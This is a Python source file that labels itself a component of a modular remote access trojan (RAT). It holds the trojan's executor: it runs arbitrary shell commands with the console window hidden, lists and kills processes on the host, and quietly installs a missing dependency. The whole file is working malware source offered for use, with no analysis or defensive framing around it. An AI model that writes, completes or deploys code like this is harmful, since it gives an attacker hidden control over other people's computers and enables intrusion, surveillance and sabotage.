# Executor Module - Shell Commands
# Modular RAT component

import subprocess
import sys
import os

def check_deps():
    try:
        import psutil
    except ImportError:
        subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'psutil', '-q'])

check_deps()
import psutil

def exec_cmd(cmd, timeout=30):
    """Execute shell command and return output"""
    try:
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE,
                               creationflags=0x08000000)
        out, err = proc.communicate(timeout=timeout)
        return out.decode('cp866', errors='ignore') + err.decode('cp866', errors='ignore')
    except subprocess.TimeoutExpired:
        proc.kill()
        return "Timeout"
    except Exception as e:
        return str(e)

def list_processes():
    """Get list of running processes"""
    procs = []
    for proc in psutil.process_iter(['pid', 'name', 'memory_info']):
        try:
            mem = proc.info['memory_info'].rss // 1024 // 1024 if proc.info['memory_info'] else 0
            procs.append({"pid": proc.info['pid'], "name": proc.info['name'], "memory": mem})
        except:
            pass
    return procs

def kill_process(pid):
    """Kill process by PID"""
    try:
        psutil.Process(pid).kill()
        return {"status": "ok"}
    except Exception as e:
        return {"error": str(e)}

# CLI entry point
if __name__ == "__main__":
    import json
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--exec" and len(sys.argv) > 2:
            print(exec_cmd(" ".join(sys.argv[2:])))
        elif action == "--processes":
            print(json.dumps(list_processes()))
        elif action == "--kill" and len(sys.argv) > 2:
            print(json.dumps(kill_process(int(sys.argv[2]))))
